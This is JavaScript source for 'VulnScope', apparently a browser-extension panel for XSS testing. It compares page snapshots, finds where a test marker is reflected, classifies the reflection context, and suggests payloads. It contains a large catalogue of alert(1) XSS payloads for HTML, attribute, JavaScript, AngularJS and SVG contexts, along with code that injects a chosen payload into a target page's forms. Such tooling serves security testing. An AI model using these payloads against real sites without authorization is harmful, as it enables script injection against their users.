// VulnScope - Context Analyzer with Manual Snapshot Comparison
// Analyzes reflection context and suggests appropriate payloads

// State
const state = {
  targetTabId: null,
  targetUrl: '',
  beforeSnapshot: null,
  afterSnapshot: null,
  testMarker: 'TESTXSS123',
  reflections: [],
  consoleLog: []
};

// Context-specific payloads database
const CONTEXT_PAYLOADS = {
  // HTML tag context - can inject new tags
  html_tag: {
    name: 'HTML Tag Context',
    description: 'Input reflected inside HTML body, can inject new tags',
    payloads: [
      '<script>alert(1)</script>',
      '<img src=x onerror=alert(1)>',
      '<svg onload=alert(1)>',
      '<body onload=alert(1)>',
      '<iframe src="javascript:alert(1)">',
      '<details open ontoggle=alert(1)>',
      '<marquee onstart=alert(1)>',
      '<video src=x onerror=alert(1)>',
      '<input onfocus=alert(1) autofocus>',
      '<select autofocus onfocus=alert(1)>',
      '<textarea autofocus onfocus=alert(1)>',
      '<keygen autofocus onfocus=alert(1)>',
      '<audio src=x onerror=alert(1)>'
    ]
  },
  
  // HTML tag context with angle brackets encoded
  html_encoded_angles: {
    name: 'HTML Context (Angle Brackets Encoded)',
    description: 'Angle brackets are HTML-encoded, need alternative vectors',
    payloads: [
      // Usually need to find another context or use existing attributes
      'Check if input appears in any attribute context instead',
      'Look for DOM-based vectors where JS processes the value'
    ]
  },
  
  // Inside an attribute with double quotes
  attr_double_quote: {
    name: 'Double-Quoted Attribute',
    description: 'Input inside a double-quoted attribute value',
    payloads: [
      '" onclick="alert(1)',
      '" onfocus="alert(1)" autofocus="',
      '" onmouseover="alert(1)" x="',
      '"><script>alert(1)</script>',
      '"><img src=x onerror=alert(1)>',
      '" accesskey="x" onclick="alert(1)" x="',
      '"><svg onload=alert(1)>',
      '" style="animation-name:x" onanimationend="alert(1)" x="'
    ]
  },
  
  // Inside an attribute with single quotes
  attr_single_quote: {
    name: 'Single-Quoted Attribute',
    description: 'Input inside a single-quoted attribute value',
    payloads: [
      "' onclick='alert(1)",
      "' onfocus='alert(1)' autofocus='",
      "' onmouseover='alert(1)' x='",
      "'><script>alert(1)</script>",
      "'><img src=x onerror=alert(1)>",
      "' accesskey='x' onclick='alert(1)' x='"
    ]
  },
  
  // href attribute
  attr_href: {
    name: 'href Attribute',
    description: 'Input reflected in href attribute',
    payloads: [
      'javascript:alert(1)',
      'javascript:alert(document.domain)',
      'javascript:/*</script><svg/onload=alert(1)>*/',
      'data:text/html,<script>alert(1)</script>',
      'javascript:alert`1`'
    ]
  },
  
  // onclick/event handler with single quotes
  event_handler_single: {
    name: 'Event Handler (Single Quotes)',
    description: 'Input inside an onclick/onevent with single quotes',
    payloads: [
      "'-alert(1)-'",
      "');alert(1);//",
      "'+alert(1)+'",
      "'-alert(1)//",
      "'*alert(1)*'",
      "\\'-alert(1)//",
      "&apos;-alert(1)-&apos;",
      "&#39;-alert(1)-&#39;",
      "http://x?&apos;-alert(1)-&apos;"
    ]
  },
  
  // onclick/event handler with double quotes  
  event_handler_double: {
    name: 'Event Handler (Double Quotes)',
    description: 'Input inside an onclick/onevent with double quotes',
    payloads: [
      '"-alert(1)-"',
      '");alert(1);//',
      '"+alert(1)+"',
      '"-alert(1)//',
      '"*alert(1)*"',
      '\\"-alert(1)//',
      '&quot;-alert(1)-&quot;'
    ]
  },
  
  // Event handler with escaped quotes
  event_handler_escaped: {
    name: 'Event Handler (Quotes Escaped)',
    description: 'Single quotes and backslash escaped in event handler - use HTML entities',
    payloads: [
      "http://x?&apos;-alert(1)-&apos;",
      "http://x?&#39;-alert(1)-&#39;",
      "http://x?%27-alert(1)-%27",
      "http://foo?'-alert(1)-'",
      "&apos;);alert(1);//",
      "&#x27;-alert(1)-&#x27;"
    ]
  },
  
  // JavaScript string single quote
  js_string_single: {
    name: 'JavaScript String (Single Quote)',
    description: 'Input inside a JS string with single quotes',
    payloads: [
      "'-alert(1)-'",
      "';alert(1);//",
      "\\';alert(1);//",
      "</script><script>alert(1)</script>",
      "'+alert(1)+'",
      "'-alert(1)//",
      "\\\\';alert(1);//"
    ]
  },
  
  // JavaScript string double quote
  js_string_double: {
    name: 'JavaScript String (Double Quote)',
    description: 'Input inside a JS string with double quotes',
    payloads: [
      '"-alert(1)-"',
      '";alert(1);//',
      '\\";alert(1);//',
      '</script><script>alert(1)</script>',
      '"+alert(1)+"',
      '"-alert(1)//'
    ]
  },
  
  // JavaScript string with escaped quotes
  js_string_escaped: {
    name: 'JavaScript String (Quotes Escaped)',
    description: 'Quotes are escaped with backslash',
    payloads: [
      '</script><script>alert(1)</script>',
      '</script><svg onload=alert(1)>',
      '\\\\";alert(1);//',
      "\\\\';alert(1);//"
    ]
  },
  
  // Template literal
  js_template_literal: {
    name: 'JavaScript Template Literal',
    description: 'Input inside backtick template literal',
    payloads: [
      '${alert(1)}',
      '${alert(document.domain)}',
      '`-alert(1)-`',
      '${constructor.constructor("alert(1)")()}',
      '${7*7}'
    ]
  },
  
  // AngularJS expression
  angular_expression: {
    name: 'AngularJS Expression',
    description: 'Input in AngularJS template context',
    payloads: [
      '{{constructor.constructor("alert(1)")()}}',
      '{{$on.constructor("alert(1)")()}}',
      '{{$eval.constructor("alert(1)")()}}',
      '{{"a]constructor.constructor(\'alert(1)\')()}}',
      '{{[].pop.constructor("alert(1)")()}}',
      '{{a]constructor.constructor(\'alert(1)\')()}}',
      '{{toString.constructor("alert(1)")()}}'
    ]
  },
  
  // DOM sink
  dom_sink: {
    name: 'DOM-based XSS',
    description: 'Input processed by JavaScript DOM sink',
    payloads: [
      '<img src=x onerror=alert(1)>',
      '<svg onload=alert(1)>',
      'javascript:alert(1)',
      '"-alert(1)-"',
      "'-alert(1)-'"
    ]
  },
  
  // Canonical link tag
  canonical_link: {
    name: 'Canonical Link Tag',
    description: 'Input in link rel=canonical href',
    payloads: [
      "' accesskey='x' onclick='alert(1)' x='",
      '" accesskey="x" onclick="alert(1)" x="',
      "javascript:alert(1)"
    ]
  },
  
  // Custom tags allowed
  custom_tag: {
    name: 'Custom HTML Tags',
    description: 'Standard tags blocked but custom tags allowed',
    payloads: [
      '<xss id=x onfocus=alert(1) tabindex=1>#x',
      '<custom onclick=alert(1)>click</custom>',
      '<x onfocus=alert(1) tabindex=1 id=x>#x',
      '<xss autofocus onfocus=alert(1)>'
    ]
  },
  
  // SVG allowed
  svg_context: {
    name: 'SVG Context',
    description: 'SVG tags are allowed',
    payloads: [
      '<svg onload=alert(1)>',
      '<svg><animatetransform onbegin=alert(1)>',
      '<svg><animate onbegin=alert(1)>',
      '<svg><set onbegin=alert(1)>',
      '<svg><discard onbegin=alert(1)>'
    ]
  }
};

// Initialize
document.addEventListener('DOMContentLoaded', () => {
  initUI();
  initTabs();
  getTargetTab();
});

// Get target tab from URL params
async function getTargetTab() {
  const params = new URLSearchParams(window.location.search);
  state.targetTabId = parseInt(params.get('tabId'));
  state.targetUrl = decodeURIComponent(params.get('url') || '');
  
  document.getElementById('targetUrl').textContent = state.targetUrl || 'No target selected';
  document.getElementById('targetUrl').title = state.targetUrl;
  
  if (state.targetTabId) {
    log('info', `Target: ${state.targetUrl}`);
    log('info', 'Ready to capture snapshots');
  } else {
    log('error', 'No target tab. Open this from the popup on a target page.');
  }
}

// Initialize UI
function initUI() {
  // Snapshot controls
  document.getElementById('takeBeforeBtn').addEventListener('click', takeBeforeSnapshot);
  document.getElementById('takeAfterBtn').addEventListener('click', takeAfterSnapshot);
  document.getElementById('compareBtn').addEventListener('click', analyzeSnapshots);
  document.getElementById('resetBtn').addEventListener('click', resetAll);
  
  // Quick actions
  document.getElementById('autoFillBtn').addEventListener('click', autoFillForms);
  document.getElementById('copyPayloadBtn').addEventListener('click', copySelectedPayload);
  document.getElementById('injectPayloadBtn').addEventListener('click', injectTestPayload);
  document.getElementById('refreshTargetBtn').addEventListener('click', refreshTarget);
  
  // Console
  document.getElementById('clearConsoleBtn').addEventListener('click', clearConsole);
  
  // Test marker input
  document.getElementById('testMarker').addEventListener('change', (e) => {
    state.testMarker = e.target.value || 'TESTXSS123';
    log('info', `Test marker updated: ${state.testMarker}`);
  });
}

// Initialize tabs
function initTabs() {
  document.querySelectorAll('.tab').forEach(tab => {
    tab.addEventListener('click', () => {
      document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
      document.querySelectorAll('.tab-content').forEach(c => c.classList.remove('active'));
      tab.classList.add('active');
      document.getElementById(`${tab.dataset.tab}-content`).classList.add('active');
    });
  });
}

// Take BEFORE snapshot
async function takeBeforeSnapshot() {
  if (!state.targetTabId) {
    log('error', 'No target tab');
    return;
  }
  
  log('info', 'Taking BEFORE snapshot...');
  
  try {
    const response = await chrome.tabs.sendMessage(state.targetTabId, { 
      action: 'CAPTURE_SNAPSHOT' 
    });
    
    if (response && response.html) {
      state.beforeSnapshot = {
        html: response.html,
        url: response.url,
        timestamp: Date.now()
      };
      
      document.getElementById('beforeStatus').textContent = '✓ Captured at ' + new Date().toLocaleTimeString();
      document.getElementById('beforeStatus').className = 'snapshot-status success';
      document.getElementById('takeAfterBtn').disabled = false;
      
      // Update raw view
      document.getElementById('beforeCode').textContent = state.beforeSnapshot.html;
      document.getElementById('beforeMeta').textContent = `URL: ${response.url} | Size: ${response.html.length} chars`;
      
      log('success', `BEFORE snapshot captured: ${response.html.length} chars`);
      log('info', 'Now fill the form with your test marker and submit');
    } else {
      log('error', 'Failed to capture snapshot');
    }
  } catch (e) {
    log('error', `Snapshot error: ${e.message}`);
    log('warning', 'Make sure you are on the target page and reload it first');
  }
}

// Take AFTER snapshot
async function takeAfterSnapshot() {
  if (!state.targetTabId) {
    log('error', 'No target tab');
    return;
  }
  
  if (!state.beforeSnapshot) {
    log('error', 'Take BEFORE snapshot first');
    return;
  }
  
  log('info', 'Taking AFTER snapshot...');
  
  try {
    const response = await chrome.tabs.sendMessage(state.targetTabId, { 
      action: 'CAPTURE_SNAPSHOT' 
    });
    
    if (response && response.html) {
      state.afterSnapshot = {
        html: response.html,
        url: response.url,
        timestamp: Date.now()
      };
      
      document.getElementById('afterStatus').textContent = '✓ Captured at ' + new Date().toLocaleTimeString();
      document.getElementById('afterStatus').className = 'snapshot-status success';
      document.getElementById('compareBtn').disabled = false;
      
      // Update raw view
      document.getElementById('afterCode').textContent = state.afterSnapshot.html;
      document.getElementById('afterMeta').textContent = `URL: ${response.url} | Size: ${response.html.length} chars`;
      
      log('success', `AFTER snapshot captured: ${response.html.length} chars`);
      log('info', 'Now click "Analyze & Compare" to find reflection points');
    } else {
      log('error', 'Failed to capture snapshot');
    }
  } catch (e) {
    log('error', `Snapshot error: ${e.message}`);
  }
}

// Analyze and compare snapshots
function analyzeSnapshots() {
  if (!state.beforeSnapshot || !state.afterSnapshot) {
    log('error', 'Both snapshots required');
    return;
  }
  
  log('info', '=== Starting Analysis ===');
  
  const before = state.beforeSnapshot.html;
  const after = state.afterSnapshot.html;
  const marker = state.testMarker;
  
  // Find differences
  const diff = findDifferences(before, after);
  displayDiff(diff);
  
  // Find where marker appears in AFTER but not in BEFORE
  const reflections = findReflections(before, after, marker);
  state.reflections = reflections;
  
  // Display analysis
  displayAnalysis(reflections);
  
  // Generate payload suggestions
  generatePayloadSuggestions(reflections);
  
  log('success', `Analysis complete. Found ${reflections.length} reflection point(s)`);
  
  // Switch to analysis tab
  document.querySelector('[data-tab="analysis"]').click();
}

// Find differences between before and after HTML
function findDifferences(before, after) {
  const beforeLines = before.split('\n');
  const afterLines = after.split('\n');
  
  const diff = {
    added: [],
    removed: [],
    changed: []
  };
  
  // Simple line-by-line comparison
  const beforeSet = new Set(beforeLines.map(l => l.trim()).filter(l => l));
  const afterSet = new Set(afterLines.map(l => l.trim()).filter(l => l));
  
  // Find added lines
  afterLines.forEach((line, idx) => {
    const trimmed = line.trim();
    if (trimmed && !beforeSet.has(trimmed)) {
      diff.added.push({ line: trimmed, lineNum: idx + 1 });
    }
  });
  
  // Find removed lines
  beforeLines.forEach((line, idx) => {
    const trimmed = line.trim();
    if (trimmed && !afterSet.has(trimmed)) {
      diff.removed.push({ line: trimmed, lineNum: idx + 1 });
    }
  });
  
  return diff;
}

// Find where the marker is reflected
function findReflections(before, after, marker) {
  const reflections = [];
  
  // Check if marker appears in AFTER
  if (!after.includes(marker)) {
    log('warning', `Marker "${marker}" not found in AFTER snapshot`);
    log('info', 'Try using a different marker or check if the data was submitted correctly');
    return reflections;
  }
  
  // Check if marker was NOT in BEFORE (to confirm it's our input)
  if (before.includes(marker)) {
    log('warning', `Marker "${marker}" already exists in BEFORE snapshot`);
    log('info', 'Consider using a more unique marker');
  }
  
  // Find all occurrences of marker in AFTER
  let pos = 0;
  while ((pos = after.indexOf(marker, pos)) !== -1) {
    const context = analyzeContext(after, pos, marker);
    reflections.push(context);
    pos += marker.length;
  }
  
  return reflections;
}

// Analyze the context of a reflection
function analyzeContext(html, position, marker) {
  const before = html.substring(Math.max(0, position - 500), position);
  const after = html.substring(position + marker.length, Math.min(html.length, position + marker.length + 200));
  const snippet = html.substring(Math.max(0, position - 100), Math.min(html.length, position + marker.length + 100));
  
  const context = {
    position: position,
    marker: marker,
    snippet: snippet,
    before: before,
    after: after,
    type: 'unknown',
    subtype: null,
    encoded: {
      angles: false,
      quotes: false,
      singleQuotes: false,
      doubleQuotes: false,
      backslash: false
    },
    suggestions: []
  };
  
  // Check what's encoded by looking for HTML entities near the marker
  const testEncodedAngles = html.includes('&lt;') || html.includes('&gt;');
  const testEncodedQuotes = html.includes('&quot;');
  const testEncodedSingleQuotes = html.includes('&#39;') || html.includes('&apos;');
  
  // Detect context type
  
  // 1. Check if inside a <script> tag
  const lastScriptOpen = before.lastIndexOf('<script');
  const lastScriptClose = before.lastIndexOf('</script');
  if (lastScriptOpen > lastScriptClose) {
    context.type = 'javascript';
    
    // Determine string type
    const nearBefore = before.slice(-50);
    const singleQuoteCount = (nearBefore.match(/'/g) || []).length;
    const doubleQuoteCount = (nearBefore.match(/"/g) || []).length;
    const backtickCount = (nearBefore.match(/`/g) || []).length;
    
    if (backtickCount % 2 === 1) {
      context.subtype = 'template_literal';
      context.suggestions.push('js_template_literal');
    } else if (nearBefore.match(/['"][^'"]*$/)) {
      if (nearBefore.match(/'[^']*$/)) {
        context.subtype = 'single_quote_string';
        context.suggestions.push('js_string_single');
      } else {
        context.subtype = 'double_quote_string';
        context.suggestions.push('js_string_double');
      }
    }
    
    log('info', `Found reflection in JavaScript context: ${context.subtype || 'general'}`);
    return context;
  }
  
  // 2. Check if inside an event handler (onclick, onload, etc.)
  const eventMatch = before.match(/\bon\w+\s*=\s*(['"])?[^'"]*$/i);
  if (eventMatch) {
    context.type = 'event_handler';
    const quote = eventMatch[1];
    
    // Check if our marker's quotes are escaped
    const fullContext = before.slice(-100) + marker + after.slice(0, 100);
    
    if (quote === "'") {
      context.subtype = 'single_quote';
      // Check for escaping
      if (fullContext.includes("\\'") || fullContext.includes("\\'" + marker.replace(/'/g, "\\'"))) {
        context.encoded.singleQuotes = true;
        context.encoded.backslash = true;
        context.suggestions.push('event_handler_escaped');
        log('info', 'Found reflection in event handler with escaped single quotes - use HTML entities!');
      } else {
        context.suggestions.push('event_handler_single');
      }
    } else if (quote === '"') {
      context.subtype = 'double_quote';
      if (fullContext.includes('\\"')) {
        context.encoded.doubleQuotes = true;
        context.encoded.backslash = true;
        context.suggestions.push('event_handler_escaped');
      } else {
        context.suggestions.push('event_handler_double');
      }
    }
    
    log('info', `Found reflection in event handler: ${context.subtype}, escaped: ${context.encoded.backslash}`);
    return context;
  }
  
  // 3. Check if inside an attribute
  const attrMatch = before.match(/<\w+[^>]*\s(\w+)\s*=\s*(['"])?[^'"]*$/i);
  if (attrMatch) {
    const attrName = attrMatch[1].toLowerCase();
    const quote = attrMatch[2];
    
    context.type = 'attribute';
    context.subtype = attrName;
    
    if (attrName === 'href' || attrName === 'src' || attrName === 'action') {
      context.suggestions.push('attr_href');
      log('info', `Found reflection in ${attrName} attribute`);
    } else if (quote === '"') {
      context.suggestions.push('attr_double_quote');
      log('info', `Found reflection in double-quoted ${attrName} attribute`);
    } else if (quote === "'") {
      context.suggestions.push('attr_single_quote');
      log('info', `Found reflection in single-quoted ${attrName} attribute`);
    }
    
    return context;
  }
  
  // 4. Check if inside a style tag
  const lastStyleOpen = before.lastIndexOf('<style');
  const lastStyleClose = before.lastIndexOf('</style');
  if (lastStyleOpen > lastStyleClose) {
    context.type = 'css';
    log('info', 'Found reflection in CSS context');
    return context;
  }
  
  // 5. Check for AngularJS context
  if (before.includes('{{') || after.includes('}}') || html.includes('ng-app')) {
    context.type = 'angular';
    context.suggestions.push('angular_expression');
    log('info', 'Found potential AngularJS context');
    return context;
  }
  
  // 6. Default: HTML context
  context.type = 'html';
  
  // Check if angle brackets would be encoded
  // Look for our marker and see if < near it becomes &lt;
  if (testEncodedAngles) {
    context.encoded.angles = true;
    context.suggestions.push('html_encoded_angles');
    log('info', 'Found reflection in HTML context with angle brackets encoded');
  } else {
    context.suggestions.push('html_tag');
    log('info', 'Found reflection in HTML context - tags may be injectable');
  }
  
  return context;
}

// Display analysis results
function displayAnalysis(reflections) {
  const container = document.getElementById('analysisResults');
  
  if (reflections.length === 0) {
    container.innerHTML = `
      <div class="empty-state warning">
        <svg width="60" height="60" viewBox="0 0 24 24" fill="none" stroke="#eab308" stroke-width="2">
          <path d="M10.29 3.86L1.82 18a2 2 0 0 0 1.71 3h16.94a2 2 0 0 0 1.71-3L13.71 3.86a2 2 0 0 0-3.42 0z"/>
          <line x1="12" y1="9" x2="12" y2="13"/><line x1="12" y1="17" x2="12.01" y2="17"/>
        </svg>
        <h3>No Reflections Found</h3>
        <p>The marker "${escapeHtml(state.testMarker)}" was not found in the AFTER snapshot</p>
        <ul>
          <li>Make sure you submitted the form with the test marker</li>
          <li>The page may redirect - take AFTER snapshot on the result page</li>
          <li>Try a different/shorter marker</li>
        </ul>
      </div>
    `;
    return;
  }
  
  container.innerHTML = reflections.map((r, idx) => `
    <div class="reflection-card">
      <div class="reflection-header">
        <span class="reflection-num">#${idx + 1}</span>
        <span class="reflection-type ${r.type}">${r.type.toUpperCase()}</span>
        ${r.subtype ? `<span class="reflection-subtype">${r.subtype}</span>` : ''}
      </div>
      
      <div class="reflection-details">
        <div class="detail-row">
          <strong>Context Type:</strong> 
          <span>${getContextDescription(r)}</span>
        </div>
        
        <div class="detail-row">
          <strong>Encoding/Escaping Detected:</strong>
          <ul class="encoding-list">
            ${r.encoded.angles ? '<li class="encoded">✗ Angle brackets (&lt; &gt;) are HTML-encoded</li>' : '<li class="not-encoded">✓ Angle brackets NOT encoded</li>'}
            ${r.encoded.singleQuotes ? '<li class="encoded">✗ Single quotes are escaped</li>' : ''}
            ${r.encoded.doubleQuotes ? '<li class="encoded">✗ Double quotes are escaped</li>' : ''}
            ${r.encoded.backslash ? '<li class="encoded">✗ Backslash escaping active</li>' : ''}
          </ul>
        </div>
        
        <div class="detail-row">
          <strong>Code Snippet:</strong>
          <pre class="code-snippet">${highlightMarker(escapeHtml(r.snippet), state.testMarker)}</pre>
        </div>
        
        <div class="detail-row">
          <strong>Suggested Attack Vectors:</strong>
          <ul class="suggestion-list">
            ${r.suggestions.map(s => `<li>${CONTEXT_PAYLOADS[s]?.name || s}</li>`).join('')}
          </ul>
        </div>
      </div>
    </div>
  `).join('');
}

// Get context description
function getContextDescription(reflection) {
  switch (reflection.type) {
    case 'javascript':
      return `Inside a &lt;script&gt; tag - ${reflection.subtype || 'JavaScript code context'}`;
    case 'event_handler':
      return `Inside an event handler (onclick, onload, etc.) - ${reflection.subtype || 'quoted'} string`;
    case 'attribute':
      return `Inside an HTML attribute: ${reflection.subtype || 'unknown'}`;
    case 'html':
      return 'HTML body context - between tags';
    case 'css':
      return 'Inside a &lt;style&gt; tag';
    case 'angular':
      return 'AngularJS template context';
    default:
      return 'Unknown context';
  }
}

// Highlight marker in snippet
function highlightMarker(html, marker) {
  const escaped = escapeHtml(marker);
  return html.replace(new RegExp(escaped, 'g'), `<mark class="marker-highlight">${escaped}</mark>`);
}

// Display diff
function displayDiff(diff) {
  const container = document.getElementById('diffContainer');
  const stats = document.getElementById('diffStats');
  
  stats.innerHTML = `
    <span class="diff-stat added">+${diff.added.length} added</span>
    <span class="diff-stat removed">-${diff.removed.length} removed</span>
  `;
  
  if (diff.added.length === 0 && diff.removed.length === 0) {
    container.innerHTML = '<div class="empty-state"><p>No differences found</p></div>';
    return;
  }
  
  let html = '<div class="diff-lines">';
  
  diff.added.forEach(item => {
    html += `<div class="diff-line added"><span class="line-num">${item.lineNum}</span><span class="line-content">+ ${escapeHtml(item.line)}</span></div>`;
  });
  
  diff.removed.forEach(item => {
    html += `<div class="diff-line removed"><span class="line-num">${item.lineNum}</span><span class="line-content">- ${escapeHtml(item.line)}</span></div>`;
  });
  
  html += '</div>';
  container.innerHTML = html;
}

// Generate payload suggestions based on detected contexts
function generatePayloadSuggestions(reflections) {
  const container = document.getElementById('payloadSuggestions');
  
  if (reflections.length === 0) {
    container.innerHTML = '<div class="empty-state"><p>Analyze snapshots first to get suggestions</p></div>';
    return;
  }
  
  let html = '';
  
  reflections.forEach((r, idx) => {
    html += `<div class="payload-group">
      <h3>Reflection #${idx + 1}: ${r.type.toUpperCase()} ${r.subtype ? `(${r.subtype})` : ''}</h3>`;
    
    r.suggestions.forEach(suggestion => {
      const payloadGroup = CONTEXT_PAYLOADS[suggestion];
      if (payloadGroup) {
        html += `
          <div class="payload-category">
            <h4>${payloadGroup.name}</h4>
            <p class="payload-desc">${payloadGroup.description}</p>
            <div class="payload-list">
              ${payloadGroup.payloads.map((p, pIdx) => `
                <div class="payload-item" onclick="selectPayload(this)" data-payload="${escapeAttr(p)}">
                  <code>${escapeHtml(p)}</code>
                  <button class="copy-btn" onclick="copyToClipboard('${escapeAttr(p)}', event)">Copy</button>
                </div>
              `).join('')}
            </div>
          </div>
        `;
      }
    });
    
    html += '</div>';
  });
  
  container.innerHTML = html;
}

// Select payload
window.selectPayload = (el) => {
  document.querySelectorAll('.payload-item').forEach(item => item.classList.remove('selected'));
  el.classList.add('selected');
  document.getElementById('testPayload').value = el.dataset.payload;
};

// Copy to clipboard
window.copyToClipboard = (text, event) => {
  event.stopPropagation();
  navigator.clipboard.writeText(text);
  log('success', 'Copied to clipboard');
};

// Copy selected payload
function copySelectedPayload() {
  const payload = document.getElementById('testPayload').value;
  if (payload) {
    navigator.clipboard.writeText(payload);
    log('success', 'Payload copied to clipboard');
  } else {
    log('warning', 'No payload selected');
  }
}

// Inject test payload
async function injectTestPayload() {
  const payload = document.getElementById('testPayload').value;
  if (!payload) {
    log('warning', 'Enter a payload first');
    return;
  }
  
  if (!state.targetTabId) {
    log('error', 'No target tab');
    return;
  }
  
  log('info', `Injecting payload: ${payload.substring(0, 50)}...`);
  
  try {
    await chrome.tabs.sendMessage(state.targetTabId, {
      action: 'INJECT_PAYLOAD',
      payload: payload
    });
    log('success', 'Payload injected into form fields');
    log('info', 'Submit the form manually to test');
  } catch (e) {
    log('error', `Injection failed: ${e.message}`);
  }
}

// Auto-fill forms with marker
async function autoFillForms() {
  if (!state.targetTabId) {
    log('error', 'No target tab');
    return;
  }
  
  const marker = state.testMarker;
  log('info', `Auto-filling forms with marker: ${marker}`);
  
  try {
    await chrome.tabs.sendMessage(state.targetTabId, {
      action: 'AUTO_FILL',
      marker: marker
    });
    log('success', 'Forms filled with test marker');
    log('info', 'Submit the form manually, then take AFTER snapshot');
  } catch (e) {
    log('error', `Auto-fill failed: ${e.message}`);
  }
}

// Reset all
function resetAll() {
  state.beforeSnapshot = null;
  state.afterSnapshot = null;
  state.reflections = [];
  
  document.getElementById('beforeStatus').textContent = 'Not taken';
  document.getElementById('beforeStatus').className = 'snapshot-status';
  document.getElementById('afterStatus').textContent = 'Not taken';
  document.getElementById('afterStatus').className = 'snapshot-status';
  
  document.getElementById('takeAfterBtn').disabled = true;
  document.getElementById('compareBtn').disabled = true;
  
  document.getElementById('beforeCode').textContent = 'No snapshot taken';
  document.getElementById('afterCode').textContent = 'No snapshot taken';
  document.getElementById('beforeMeta').textContent = '';
  document.getElementById('afterMeta').textContent = '';
  
  document.getElementById('analysisResults').innerHTML = `
    <div class="empty-state">
      <svg width="80" height="80" viewBox="0 0 24 24" fill="none" stroke="#333" stroke-width="1">
        <circle cx="12" cy="12" r="10"/><path d="M12 6v6l4 2"/>
      </svg>
      <h3>No Analysis Yet</h3>
      <p>Follow the steps on the left to capture and analyze snapshots</p>
    </div>
  `;
  
  document.getElementById('diffContainer').innerHTML = '<div class="empty-state"><p>Compare snapshots to see differences</p></div>';
  document.getElementById('payloadSuggestions').innerHTML = '<div class="empty-state"><p>Analyze snapshots first</p></div>';
  
  log('info', 'Reset complete - ready for new analysis');
}

// Refresh target
async function refreshTarget() {
  if (state.targetTabId) {
    try {
      await chrome.tabs.reload(state.targetTabId);
      log('info', 'Target page refreshed');
    } catch (e) {
      log('error', 'Could not refresh target');
    }
  }
}

// Console logging
function log(type, message) {
  const timestamp = new Date().toLocaleTimeString();
  state.consoleLog.push({ type, message, timestamp });
  
  const consoleEl = document.getElementById('consoleOutput');
  const line = document.createElement('div');
  line.className = `console-line ${type}`;
  line.innerHTML = `<span class="timestamp">[${timestamp}]</span> ${escapeHtml(message)}`;
  consoleEl.appendChild(line);
  consoleEl.scrollTop = consoleEl.scrollHeight;
}

function clearConsole() {
  state.consoleLog = [];
  document.getElementById('consoleOutput').innerHTML = '<div class="console-line info">[VulnScope] Console cleared</div>';
}

// Escape utilities
function escapeHtml(str) {
  if (!str) return '';
  const div = document.createElement('div');
  div.textContent = str;
  return div.innerHTML;
}

function escapeAttr(str) {
  if (!str) return '';
  return str.replace(/"/g, '&quot;').replace(/'/g, '&#39;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
}